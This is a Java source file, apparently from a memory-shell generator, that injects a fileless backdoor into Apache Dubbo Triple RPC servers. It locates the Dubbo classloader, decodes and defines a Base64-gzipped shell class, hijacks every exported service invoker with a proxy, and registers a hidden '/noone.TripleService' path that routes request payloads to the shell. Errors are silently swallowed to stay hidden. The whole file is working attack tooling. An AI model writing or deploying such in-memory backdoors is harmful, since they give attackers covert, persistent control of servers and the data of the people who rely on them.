package com.noone.javagen.injector;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.lang.reflect.Proxy;
import java.util.Base64;
import java.util.Collection;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.Map;
import java.util.Set;
import java.util.zip.GZIPInputStream;

public class DubboTripleInjector implements InvocationHandler {

    private static String msg = "";
    private static boolean ok = false;

    private Object shell;
    private Object delegateInvoker;

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public DubboTripleInjector() {
        if (ok) {
            return;
        }
        try {
            msg = inject() ? "[*] dubbo triple ready" : "[-] no active triple server/protocol found";
        } catch (Throwable t) {
            msg = "[-] dubbo triple inject failed: " + t.getClass().getName() + ": " + t.getMessage();
        }
        ok = true;
    }

    private DubboTripleInjector(Object shell, Object delegateInvoker) {
        this.shell = shell;
        this.delegateInvoker = delegateInvoker;
    }

    public String toString() {
        return msg;
    }

    @Override
    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        String name = method.getName();
        if ("equals".equals(name) && args != null && args.length == 1) {
            return Boolean.valueOf(proxy == args[0]);
        }
        if ("hashCode".equals(name) && (args == null || args.length == 0)) {
            return Integer.valueOf(System.identityHashCode(proxy));
        }
        if ("toString".equals(name) && (args == null || args.length == 0)) {
            return "DubboTripleProxy[" + getClassName() + "]";
        }
        if ("invoke".equals(name) && args != null && args.length == 1) {
            Object invocation = args[0];
            Map<String, String> headers = extractHeaders(invocation);
            byte[] raw = extractRawPayload(invocation);
            if (raw != null) {
                Object[] out = new Object[1];
                if (shell != null && shell.equals(new Object[]{"triple", headers, raw, out}) && out[0] != null) {
                    Object res = buildRpcResult(invocation, out[0]);
                    if (res != null) {
                        return res;
                    }
                }
            }
            if (delegateInvoker != null) {
                return forwardInvoke(method, delegateInvoker, args);
            }
            return buildRpcResult(invocation, null);
        }
        if (delegateInvoker != null) {
            return forwardInvoke(method, delegateInvoker, args);
        }
        return null;
    }

    public boolean inject() throws Exception {
        ClassLoader cl = findTripleClassLoader();
        if (cl == null) {
            return false;
        }
        Object shellInstance = loadShell(cl);
        boolean injected = false;

        injected |= injectIntoTripleExporters(cl, shellInstance);
        injected |= registerPathResolverInvoker(cl, shellInstance);
        return injected;
    }

    private boolean injectIntoTripleExporters(ClassLoader cl, Object shellInstance) {
        boolean wrapped = false;
        try {
            Class<?> triCls = Class.forName("org.apache.dubbo.rpc.protocol.tri.TripleProtocol", false, cl);
            Class<?> protoIface = Class.forName("org.apache.dubbo.rpc.Protocol", false, cl);
            Class<?> invIface = Class.forName("org.apache.dubbo.rpc.Invoker", false, cl);

            Class<?> fwCls = Class.forName("org.apache.dubbo.rpc.model.FrameworkModel", false, cl);
            Object fwList = fwCls.getMethod("getAllInstances", new Class[0]).invoke(null, new Object[0]);
            if (fwList instanceof Collection) {
                Iterator<?> it = ((Collection<?>) fwList).iterator();
                while (it.hasNext()) {
                    Object fw = it.next();
                    try {
                        Object loader = fw.getClass().getMethod("getExtensionLoader", new Class[]{Class.class})
                                .invoke(fw, new Object[]{protoIface});
                        Object cached = getFieldValue(loader, "cachedInstances");
                        if (cached instanceof Map) {
                            Object holder = ((Map<?, ?>) cached).get("tri");
                            Object triProto = getFieldValue(holder, "value");
                            if (triCls.isInstance(triProto)) {
                                wrapped |= wrapProtocol(triProto, invIface, cl, shellInstance);
                            }
                        }
                    } catch (Throwable ignored) {
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        return wrapped;
    }

    private boolean wrapProtocol(Object protocol, Class<?> invIface, ClassLoader cl, Object shellInstance) {
        boolean wrapped = false;
        Object exportersObj = getFieldValue(protocol, "exporterMap");
        if (!(exportersObj instanceof Map)) {
            return false;
        }
        Iterator<?> it = ((Map<?, ?>) exportersObj).values().iterator();
        while (it.hasNext()) {
            Object exporter = it.next();
            Field f = findField(exporter.getClass(), "invoker");
            if (f == null) continue;
            try {
                f.setAccessible(true);
                Object cur = f.get(exporter);
                if (cur == null) continue;
                if (Proxy.isProxyClass(cur.getClass()) && Proxy.getInvocationHandler(cur) instanceof DubboTripleInjector) {
                    wrapped = true;
                    continue;
                }
                Object proxy = Proxy.newProxyInstance(cl, new Class[]{invIface},
                        new DubboTripleInjector(shellInstance, cur));
                setFieldValue(exporter, f, proxy);
                wrapped = true;
            } catch (Throwable ignored) {
            }
        }
        return wrapped;
    }

    private boolean registerPathResolverInvoker(ClassLoader cl, Object shellInstance) {
        String[] resolverClassNames = new String[]{
                "org.apache.dubbo.rpc.PathResolver",
                "org.apache.dubbo.rpc.protocol.tri.PathResolver"
        };
        boolean registered = false;
        Class<?> invIface;
        try {
            invIface = Class.forName("org.apache.dubbo.rpc.Invoker", false, cl);
        } catch (Throwable ignored) {
            return false;
        }
        String path = normalizePath(getUrlPattern());

        for (int r = 0; r < resolverClassNames.length; r++) {
            try {
                Class<?> resolverCls = Class.forName(resolverClassNames[r], false, cl);
                Class<?> fwCls = Class.forName("org.apache.dubbo.rpc.model.FrameworkModel", false, cl);
                Object fwList = fwCls.getMethod("getAllInstances", new Class[0]).invoke(null, new Object[0]);
                if (fwList instanceof Collection) {
                    Iterator<?> it = ((Collection<?>) fwList).iterator();
                    while (it.hasNext()) {
                        Object fw = it.next();
                        try {
                            Object loader = fw.getClass().getMethod("getExtensionLoader", new Class[]{Class.class})
                                    .invoke(fw, new Object[]{resolverCls});
                            Object resolver = loader.getClass().getMethod("getDefaultExtension", new Class[0])
                                    .invoke(loader, new Object[0]);
                            if (resolver != null) {
                                Object proxy = Proxy.newProxyInstance(cl, new Class[]{invIface},
                                        new DubboTripleInjector(shellInstance, null));
                                Method addMethod = resolver.getClass().getMethod("add", new Class[]{String.class, invIface});
                                addMethod.invoke(resolver, new Object[]{path, proxy});
                                registered = true;
                            }
                        } catch (Throwable ignored) {
                        }
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        return registered;
    }

    private static String normalizePath(String p) {
        if (p == null || p.length() == 0 || "/*".equals(p) || "{{urlPattern}}".equals(p)) {
            return "/noone.TripleService";
        }
        return p.startsWith("/") ? p : ("/" + p);
    }

    private static Map<String, String> extractHeaders(Object invocation) {
        Map<String, String> headers = new LinkedHashMap<String, String>();
        if (invocation == null) return headers;
        try {
            Method m = invocation.getClass().getMethod("getObjectAttachments", new Class[0]);
            Object obj = m.invoke(invocation, new Object[0]);
            if (obj instanceof Map) {
                Iterator<?> it = ((Map<?, ?>) obj).entrySet().iterator();
                while (it.hasNext()) {
                    Map.Entry<?, ?> e = (Map.Entry<?, ?>) it.next();
                    if (e.getKey() != null && e.getValue() != null) {
                        headers.put(String.valueOf(e.getKey()), String.valueOf(e.getValue()));
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        return headers;
    }

    private static byte[] extractRawPayload(Object invocation) {
        if (invocation == null) return null;
        try {
            Method m = invocation.getClass().getMethod("getArguments", new Class[0]);
            Object obj = m.invoke(invocation, new Object[0]);
            if (obj instanceof Object[]) {
                Object[] args = (Object[]) obj;
                for (int i = 0; i < args.length; i++) {
                    if (args[i] instanceof byte[]) {
                        return (byte[]) args[i];
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        return null;
    }

    private static Object buildRpcResult(Object invocation, Object value) {
        ClassLoader cl = invocation.getClass().getClassLoader();
        try {
            Class<?> asyncCls = Class.forName("org.apache.dubbo.rpc.AsyncRpcResult", false, cl);
            Class<?> invCls = Class.forName("org.apache.dubbo.rpc.Invocation", false, cl);
            Method factory = asyncCls.getMethod("newDefaultAsyncResult", new Class[]{Object.class, invCls});
            return factory.invoke(null, new Object[]{value, invocation});
        } catch (Throwable ignored) {
        }
        try {
            Class<?> appCls = Class.forName("org.apache.dubbo.rpc.AppResponse", false, cl);
            return appCls.getConstructor(new Class[]{Object.class}).newInstance(new Object[]{value});
        } catch (Throwable ignored) {
        }
        return null;
    }

    private ClassLoader findTripleClassLoader() {
        ClassLoader ctx = Thread.currentThread().getContextClassLoader();
        if (hasTripleClasses(ctx)) return ctx;
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread t : threads) {
            if (t == null) continue;
            if (hasTripleClasses(t.getContextClassLoader())) return t.getContextClassLoader();
            if (hasTripleClasses(t.getClass().getClassLoader())) return t.getClass().getClassLoader();
        }
        if (hasTripleClasses(getClass().getClassLoader())) return getClass().getClassLoader();
        return null;
    }

    private static boolean hasTripleClasses(ClassLoader cl) {
        if (cl == null) return false;
        try {
            Class.forName("org.apache.dubbo.rpc.protocol.tri.TripleProtocol", false, cl);
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private Object loadShell(ClassLoader cl) throws Exception {
        Class<?> clazz;
        try {
            clazz = cl.loadClass(getClassName());
        } catch (Throwable ignored) {
            byte[] raw = gzipDecompress(Base64.getDecoder().decode(getBase64String()));
            Method defineClass = ClassLoader.class.getDeclaredMethod(
                    "defineClass", new Class[]{byte[].class, Integer.TYPE, Integer.TYPE});
            defineClass.setAccessible(true);
            clazz = (Class<?>) defineClass.invoke(cl, new Object[]{raw, Integer.valueOf(0), Integer.valueOf(raw.length)});
        }
        return clazz.newInstance();
    }

    private static Object forwardInvoke(Method method, Object target, Object[] args) throws Throwable {
        try {
            return method.invoke(target, args);
        } catch (InvocationTargetException e) {
            throw e.getTargetException();
        }
    }

    private static Field findField(Class<?> cls, String name) {
        while (cls != null && cls != Object.class) {
            try {
                return cls.getDeclaredField(name);
            } catch (NoSuchFieldException ignored) {
                cls = cls.getSuperclass();
            }
        }
        return null;
    }

    private static Object getFieldValue(Object target, String name) {
        if (target == null) return null;
        Field f = findField(target.getClass(), name);
        if (f == null) return null;
        try {
            f.setAccessible(true);
            return f.get(target);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static void setFieldValue(Object target, Field f, Object val) throws Exception {
        f.setAccessible(true);
        if (Modifier.isFinal(f.getModifiers())) {
            try {
                Field mod = Field.class.getDeclaredField("modifiers");
                mod.setAccessible(true);
                mod.setInt(f, f.getModifiers() & ~Modifier.FINAL);
            } catch (Throwable ignored) {
            }
        }
        f.set(target, val);
    }

    private static byte[] gzipDecompress(byte[] data) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzip = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            byte[] buf = new byte[4096];
            int n;
            while ((n = gzip.read(buf)) >= 0) {
                out.write(buf, 0, n);
            }
        } finally {
            gzip.close();
        }
        return out.toByteArray();
    }
}
